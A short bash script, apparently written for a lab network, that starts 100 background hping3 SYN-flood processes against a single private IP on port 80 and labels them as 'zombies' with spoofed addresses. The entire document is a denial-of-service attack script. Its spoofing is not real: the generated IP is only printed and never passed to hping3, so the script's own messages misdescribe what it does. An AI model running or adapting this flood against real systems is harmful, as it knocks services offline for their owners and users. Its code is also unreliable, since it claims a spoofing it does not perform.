#!/bin/bash

TARGET=192.168.60.6
PORT=80

echo "Starting zombie SYN flood..."

for i in {1..100}
do
  IP="192.168.1.$((100+i))"
  echo "Launching zombie with spoofed IP $IP"
  sudo hping3 -S --flood -p $PORT $TARGET &
done

echo "Attack running..."

